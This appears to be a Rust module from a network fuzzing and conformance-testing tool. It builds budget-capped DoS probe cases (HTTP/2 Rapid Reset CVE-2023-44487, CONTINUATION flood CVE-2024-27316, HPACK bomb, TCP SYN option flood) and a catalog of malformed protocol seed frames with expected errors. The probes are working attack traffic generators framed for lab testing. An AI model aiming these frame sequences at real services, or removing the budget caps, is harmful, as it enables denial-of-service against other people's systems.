//! Budgeted DoS-class probes (`[policy.wire] dos_probes = true`) and minimal conformance seed
//! corpora (ADR 0005 Decision 4, synthesis §§22–23).
//!
//! Pure and I/O-free (`#![forbid(unsafe_code)]`):
//! - DoS probes are kept separate from regular fuzz strategies and require an explicit
//!   [`DosProbeBudget`] (`max_frames`, `max_bytes`, `pps`) checked before any frame is generated.
//! - Conformance seeds provide minimal self-contained frames with RFC references and expected
//!   stack error responses (no third-party GPL code).

use serde::{Deserialize, Serialize};

use crate::case::{Case, CaseError, Fixup, Lineage, Seed, Send, Step};
use crate::mutate::{Op, OpEntry};
use crate::registry::Registry;
use crate::value::{Hex, Value};

/// Hard ceiling on frames any single DoS probe invocation may generate.
pub const MAX_DOS_PROBE_FRAMES: usize = 512;
/// Hard ceiling on total payload bytes across one DoS probe invocation (512 KiB).
pub const MAX_DOS_PROBE_BYTES: usize = 512 * 1024;

/// Named DoS-class probe recipes (ADR 0005 Decision 4, synthesis §23).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum DosProbeKind {
    /// HTTP/2 Rapid Reset (CVE-2023-44487): alternating HEADERS + RST_STREAM across rising streams.
    RapidReset,
    /// HTTP/2 CONTINUATION flood (CVE-2024-27316): HEADERS without END_HEADERS + CONTINUATION burst.
    ContinuationFlood,
    /// HTTP/2 HPACK indexed-header expansion bomb in a single HEADERS block.
    HpackBomb,
    /// TCP SYN burst with maximal option chains across distinct source ports.
    SynOptionFlood,
}

impl DosProbeKind {
    pub const fn name(self) -> &'static str {
        match self {
            Self::RapidReset => "rapid_reset",
            Self::ContinuationFlood => "continuation_flood",
            Self::HpackBomb => "hpack_bomb",
            Self::SynOptionFlood => "syn_option_flood",
        }
    }

    pub fn parse(name: &str) -> Option<Self> {
        match name {
            "rapid_reset" => Some(Self::RapidReset),
            "continuation_flood" => Some(Self::ContinuationFlood),
            "hpack_bomb" => Some(Self::HpackBomb),
            "syn_option_flood" => Some(Self::SynOptionFlood),
            _ => None,
        }
    }
}

/// Metadata describing one budgeted DoS-class probe.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
pub struct DosProbeInfo {
    pub name: &'static str,
    pub protocol: &'static str,
    pub reference: &'static str,
    pub doc: &'static str,
}

/// All available budgeted DoS-class probes.
pub const DOS_PROBES: &[DosProbeInfo] = &[
    DosProbeInfo {
        name: "rapid_reset",
        protocol: "http2",
        reference: "CVE-2023-44487",
        doc: "Alternating HTTP/2 HEADERS + RST_STREAM pairs across rising odd stream IDs.",
    },
    DosProbeInfo {
        name: "continuation_flood",
        protocol: "http2",
        reference: "CVE-2024-27316",
        doc: "HTTP/2 HEADERS without END_HEADERS followed by a budgeted burst of CONTINUATION frames.",
    },
    DosProbeInfo {
        name: "hpack_bomb",
        protocol: "http2",
        reference: "RFC 7541 / HPACK bomb",
        doc: "Dense indexed-header HPACK block inside an HTTP/2 HEADERS frame within byte budget.",
    },
    DosProbeInfo {
        name: "syn_option_flood",
        protocol: "tcp",
        reference: "RFC 9293",
        doc: "Budgeted burst of TCP SYN frames with maximal option padding across distinct source ports.",
    },
];

/// Explicit resource budget governing one DoS-class probe (synthesis §23).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct DosProbeBudget {
    pub max_frames: usize,
    pub max_bytes: usize,
    pub pps: u32,
}

impl Default for DosProbeBudget {
    fn default() -> Self {
        Self {
            max_frames: 64,
            max_bytes: 32 * 1024,
            pps: 200,
        }
    }
}

/// Pre-expansion plan computed before any frame is generated or sent.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct DosProbePlan {
    pub probe: String,
    pub planned_frames: usize,
    pub planned_bytes: usize,
    pub delay_us_per_frame: u64,
}

#[derive(Debug, Clone, PartialEq, Eq, thiserror::Error)]
pub enum DosProbeError {
    #[error("unknown DoS probe `{0}`; see DOS_PROBES")]
    Unknown(String),
    #[error("invalid DoS probe budget: {0}")]
    InvalidBudget(String),
    #[error("DoS probe `{probe}` exceeds budget: {detail}")]
    BudgetExceeded { probe: String, detail: String },
    #[error("failed to seal DoS probe Case: {0}")]
    Case(#[from] CaseError),
}

fn validate_budget(budget: DosProbeBudget) -> Result<(), DosProbeError> {
    if budget.max_frames == 0 || budget.max_frames > MAX_DOS_PROBE_FRAMES {
        return Err(DosProbeError::InvalidBudget(format!(
            "max_frames must be in 1..={MAX_DOS_PROBE_FRAMES}, got {}",
            budget.max_frames
        )));
    }
    if budget.max_bytes == 0 || budget.max_bytes > MAX_DOS_PROBE_BYTES {
        return Err(DosProbeError::InvalidBudget(format!(
            "max_bytes must be in 1..={MAX_DOS_PROBE_BYTES}, got {}",
            budget.max_bytes
        )));
    }
    if budget.pps == 0 {
        return Err(DosProbeError::InvalidBudget(
            "pps must be greater than zero".into(),
        ));
    }
    Ok(())
}

/// Plan a budgeted DoS-class probe without building any frames.
pub fn plan_dos_probe(
    kind: DosProbeKind,
    count: usize,
    budget: DosProbeBudget,
) -> Result<DosProbePlan, DosProbeError> {
    validate_budget(budget)?;
    if count == 0 {
        return Err(DosProbeError::InvalidBudget(
            "probe count must be greater than zero".into(),
        ));
    }
    let (planned_frames, est_frame_bytes) = match kind {
        // Each pair is HEADERS (9 + 6 = 15B) + RST_STREAM (9 + 4 = 13B).
        DosProbeKind::RapidReset => (count.saturating_mul(2), 15usize),
        // 1 opening HEADERS (15B) + `count` CONTINUATION frames (9 + 8 = 17B).
        DosProbeKind::ContinuationFlood => (count.saturating_add(1), 17usize),
        // `count` HPACK bomb HEADERS frames (9 + 128 = 137B each).
        DosProbeKind::HpackBomb => (count, 137usize),
        // `count` Ethernet+IPv4+TCP SYN frames (14 + 20 + 60 = 94B each).
        DosProbeKind::SynOptionFlood => (count, 94usize),
    };
    let planned_bytes = planned_frames.saturating_mul(est_frame_bytes);
    if planned_frames > budget.max_frames {
        return Err(DosProbeError::BudgetExceeded {
            probe: kind.name().into(),
            detail: format!(
                "planned {planned_frames} frames exceeds budget max_frames={}",
                budget.max_frames
            ),
        });
    }
    if planned_bytes > budget.max_bytes {
        return Err(DosProbeError::BudgetExceeded {
            probe: kind.name().into(),
            detail: format!(
                "planned {planned_bytes} bytes exceeds budget max_bytes={}",
                budget.max_bytes
            ),
        });
    }
    let delay_us_per_frame = 1_000_000u64 / u64::from(budget.pps);
    Ok(DosProbePlan {
        probe: kind.name().into(),
        planned_frames,
        planned_bytes,
        delay_us_per_frame,
    })
}

/// Encode one raw HTTP/2 frame (`length:24, type:8, flags:8, stream_id:32, payload`).
fn h2_frame(frame_type: u8, flags: u8, stream_id: u32, payload: &[u8]) -> Vec<u8> {
    let len = payload.len() as u32;
    let mut out = Vec::with_capacity(9 + payload.len());
    out.push(((len >> 16) & 0xff) as u8);
    out.push(((len >> 8) & 0xff) as u8);
    out.push((len & 0xff) as u8);
    out.push(frame_type);
    out.push(flags);
    out.extend_from_slice(&(stream_id & 0x7fff_ffff).to_be_bytes());
    out.extend_from_slice(payload);
    out
}

/// Build a sealed, budgeted [`Case`] for `kind`.
///
/// For `SynOptionFlood`, `seed` should be an Ethernet+IPv4+TCP seed frame (if `None`, a built-in
/// lab TCP SYN seed is used). For HTTP/2 probes, each step emits a raw HTTP/2 frame sequence
/// carrying deterministic stream IDs and explicit `reason` annotations.
pub fn build_dos_probe_case(
    reg: &Registry,
    kind: DosProbeKind,
    count: usize,
    seed: Option<&Seed>,
    budget: DosProbeBudget,
) -> Result<(DosProbePlan, Case), DosProbeError> {
    let plan = plan_dos_probe(kind, count, budget)?;
    let mut case = match kind {
        DosProbeKind::RapidReset => {
            let mut seeds = Vec::with_capacity(count * 2);
            let mut steps = Vec::with_capacity(count * 2);
            // Minimal HPACK GET / (:method=GET 0x82, :scheme=https 0x87, :path=/ 0x84)
            let hpack = [0x82u8, 0x87, 0x84];
            for i in 0..count {
                let sid = (i as u32) * 2 + 1;
                let hdr = h2_frame(0x01, 0x05, sid, &hpack); // HEADERS | END_STREAM | END_HEADERS
                let rst = h2_frame(0x03, 0x00, sid, &8u32.to_be_bytes()); // RST_STREAM (CANCEL)
                let idx_h = seeds.len();
                seeds.push(Seed::new("raw", &hdr));
                steps.push(Step::Send(Send {
                    seed: idx_h,
                    ops: vec![],
                    delay_us: if i == 0 { 0 } else { plan.delay_us_per_frame },
                }));
                let idx_r = seeds.len();
                seeds.push(Seed::new("raw", &rst));
                steps.push(Step::Send(Send {
                    seed: idx_r,
                    ops: vec![],
                    delay_us: 0,
                }));
            }
            let mut c = Case::new(seeds);
            c.steps = steps;
            c
        }
        DosProbeKind::ContinuationFlood => {
            let mut seeds = Vec::with_capacity(count + 1);
            let mut steps = Vec::with_capacity(count + 1);
            // Opening HEADERS without END_HEADERS (flags=0x00) on stream 1.
            let open = h2_frame(0x01, 0x00, 1, &[0x82, 0x87, 0x84]);
            seeds.push(Seed::new("raw", &open));
            steps.push(Step::Send(Send {
                seed: 0,
                ops: vec![],
                delay_us: 0,
            }));
            // `count` CONTINUATION frames (type=0x09) without END_HEADERS.
            let cont_payload = [0x40u8, 0x01, b'x', 0x01, b'1', 0x40, 0x01, b'y'];
            for i in 0..count {
                let cont = h2_frame(0x09, 0x00, 1, &cont_payload);
                let idx = seeds.len();
                seeds.push(Seed::new("raw", &cont));
                steps.push(Step::Send(Send {
                    seed: idx,
                    ops: vec![],
                    delay_us: if i == 0 { 0 } else { plan.delay_us_per_frame },
                }));
            }
            let mut c = Case::new(seeds);
            c.steps = steps;
            c
        }
        DosProbeKind::HpackBomb => {
            // 128 repeated indexed-header references (0xbe = dynamic index 62) in one HEADERS frame.
            let bomb_payload = vec![0xbeu8; 128];
            let frame = h2_frame(0x01, 0x05, 1, &bomb_payload);
            let mut c = Case::new(vec![Seed::new("raw", &frame)]);
            for i in 0..count {
                c.steps.push(Step::Send(Send {
                    seed: 0,
                    ops: vec![],
                    delay_us: if i == 0 { 0 } else { plan.delay_us_per_frame },
                }));
            }
            c
        }
        DosProbeKind::SynOptionFlood => {
            let base = seed.cloned().unwrap_or_else(default_lab_tcp_syn_seed);
            let mut c = Case::new(vec![base]);
            c.fixup = Fixup::RecomputeAll;
            for i in 0..count {
                let sport = 20_000u64 + (i as u64);
                c.steps.push(Step::Send(Send {
                    seed: 0,
                    ops: vec![OpEntry {
                        op: Op::Set {
                            path: "tcp.src_port".into(),
                            value: Value::Uint(sport),
                        },
                        reason: Some(format!("syn_option_flood source port {sport}")),
                        from: Some("dos:syn_option_flood".into()),
                    }],
                    delay_us: if i == 0 { 0 } else { plan.delay_us_per_frame },
                }));
            }
            c
        }
    };
    case.lineage = Lineage {
        parent: seed.and_then(|s| s.name.clone()),
        strategy: Some(format!("dos:{}", kind.name())),
        mutation_seed: None,
        variant: Some(count),
    };
    case.seal(reg)?;
    Ok((plan, case))
}

fn default_lab_tcp_syn_seed() -> Seed {
    // Ethernet + IPv4 (10.9.0.1 -> 10.9.0.2) + TCP SYN (sport=20000, dport=80, MSS+WScale+NOP).
    let mut b = vec![
        2, 0, 0, 0, 0, 2, // dst mac
        2, 0, 0, 0, 0, 1, // src mac
        0x08, 0x00, // IPv4
        0x45, 0x00, 0x00, 0x30, 0x00, 0x01, 0x00, 0x00, 64, 6, 0, 0, // IPv4 hdr
        10, 9, 0, 1, // src
        10, 9, 0, 2, // dst
    ];
    // TCP header (28 bytes: 20 fixed + 8 options: MSS=1460, NOP, WScale=7, NOP)
    b.extend_from_slice(&[
        0x4e, 0x20, 0x00, 0x50, // src=20000, dst=80
        0x00, 0x00, 0x00, 0x01, // seq=1
        0x00, 0x00, 0x00, 0x00, // ack=0
        0x70, 0x02, 0xff, 0xff, // data_offset=7 (28B), SYN, win=65535
        0x00, 0x00, 0x00, 0x00, // csum, urg
        0x02, 0x04, 0x05, 0xb4, // MSS 1460
        0x01, 0x03, 0x03, 0x07, // NOP + WScale 7
    ]);
    let mut s = Seed::new("ethernet", &b);
    s.name = Some("lab-tcp-syn".into());
    s
}

// ── Conformance seed catalog (synthesis §22) ───────────────────────────────────────────────────

/// One minimal conformance seed frame with its suite origin, RFC reference, and expected error.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ConformanceSeed {
    pub id: String,
    pub suite: String,
    pub protocol: String,
    pub reference: String,
    pub first: String,
    pub expected_error: String,
    pub frame: Hex,
}

/// Return the built-in deterministic conformance seed corpus (`h2spec`, `h3spec`, `autobahn`,
/// `rfc-tcp-ip`) with known expected error responses (synthesis §22).
pub fn conformance_seeds() -> Vec<ConformanceSeed> {
    vec![
        ConformanceSeed {
            id: "h2spec-stream-0-data".into(),
            suite: "h2spec".into(),
            protocol: "http2".into(),
            reference: "RFC 9113 §6.1".into(),
            first: "raw".into(),
            expected_error: "PROTOCOL_ERROR".into(),
            frame: Hex(h2_frame(0x00, 0x00, 0, b"hi")),
        },
        ConformanceSeed {
            id: "h2spec-ping-nonzero-stream".into(),
            suite: "h2spec".into(),
            protocol: "http2".into(),
            reference: "RFC 9113 §6.7".into(),
            first: "raw".into(),
            expected_error: "PROTOCOL_ERROR".into(),
            frame: Hex(h2_frame(0x06, 0x00, 1, &[0u8; 8])),
        },
        ConformanceSeed {
            id: "h3spec-quic-zero-version".into(),
            suite: "h3spec".into(),
            protocol: "quic".into(),
            reference: "RFC 9000 §17.2.1".into(),
            first: "raw".into(),
            expected_error: "VERSION_NEGOTIATION".into(),
            // Long header (0xc0), version 0x00000000 (reserved for version negotiation), DCID=4, SCID=4.
            frame: Hex(vec![
                0xc0, 0x00, 0x00, 0x00, 0x00, 0x04, 1, 2, 3, 4, 0x04, 5, 6, 7, 8,
            ]),
        },
        ConformanceSeed {
            id: "autobahn-unmasked-client-text".into(),
            suite: "autobahn".into(),
            protocol: "websocket".into(),
            reference: "RFC 6455 §5.1".into(),
            first: "raw".into(),
            expected_error: "CLOSE_1002_PROTOCOL_ERROR".into(),
            // FIN=1, opcode=text(1), MASK=0 (forbidden from client), len=2, "hi".
            frame: Hex(vec![0x81, 0x02, b'h', b'i']),
        },
        ConformanceSeed {
            id: "autobahn-fragmented-ping".into(),
            suite: "autobahn".into(),
            protocol: "websocket".into(),
            reference: "RFC 6455 §5.5".into(),
            first: "raw".into(),
            expected_error: "CLOSE_1002_PROTOCOL_ERROR".into(),
            // FIN=0 (forbidden on control frame), opcode=ping(9), MASK=1, len=0, mask=0.
            frame: Hex(vec![0x09, 0x80, 0, 0, 0, 0]),
        },
        ConformanceSeed {
            id: "rfc-tcp-syn-fin".into(),
            suite: "rfc-tcp-ip".into(),
            protocol: "tcp".into(),
            reference: "RFC 9293 §3.5".into(),
            first: "ethernet".into(),
            expected_error: "DROP_OR_RST".into(),
            frame: {
                let mut f = default_lab_tcp_syn_seed().frame.0;
                // Set FIN bit alongside SYN (0x03).
                f[14 + 20 + 13] = 0x03;
                Hex(f)
            },
        },
    ]
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn dos_probes_plan_build_seal_and_enforce_budgets() {
        let reg = Registry::standard();
        let budget = DosProbeBudget {
            max_frames: 20,
            max_bytes: 8192,
            pps: 500,
        };
        for kind in [
            DosProbeKind::RapidReset,
            DosProbeKind::ContinuationFlood,
            DosProbeKind::HpackBomb,
            DosProbeKind::SynOptionFlood,
        ] {
            let (plan, case) = build_dos_probe_case(&reg, kind, 4, None, budget).unwrap();
            assert!(!case.id.is_empty());
            assert_eq!(case.steps.len(), plan.planned_frames);
            assert!(plan.planned_frames <= budget.max_frames);
            assert!(plan.planned_bytes <= budget.max_bytes);
            assert_eq!(
                case.lineage.strategy.as_deref(),
                Some(format!("dos:{}", kind.name()).as_str())
            );
        }

        // Exceeding max_frames fails closed before building.
        let tight = DosProbeBudget {
            max_frames: 4,
            max_bytes: 8192,
            pps: 500,
        };
        assert!(matches!(
            plan_dos_probe(DosProbeKind::RapidReset, 5, tight),
            Err(DosProbeError::BudgetExceeded { .. })
        ));
        // Zero budget fails closed.
        assert!(matches!(
            plan_dos_probe(
                DosProbeKind::HpackBomb,
                1,
                DosProbeBudget {
                    max_frames: 0,
                    max_bytes: 1024,
                    pps: 10,
                }
            ),
            Err(DosProbeError::InvalidBudget(_))
        ));
    }

    #[test]
    fn conformance_seeds_cover_expected_suites_with_non_empty_frames() {
        let seeds = conformance_seeds();
        for suite in ["h2spec", "h3spec", "autobahn", "rfc-tcp-ip"] {
            assert!(
                seeds
                    .iter()
                    .any(|s| s.suite == suite && !s.frame.0.is_empty()),
                "missing seed for suite {suite}"
            );
        }
    }
}
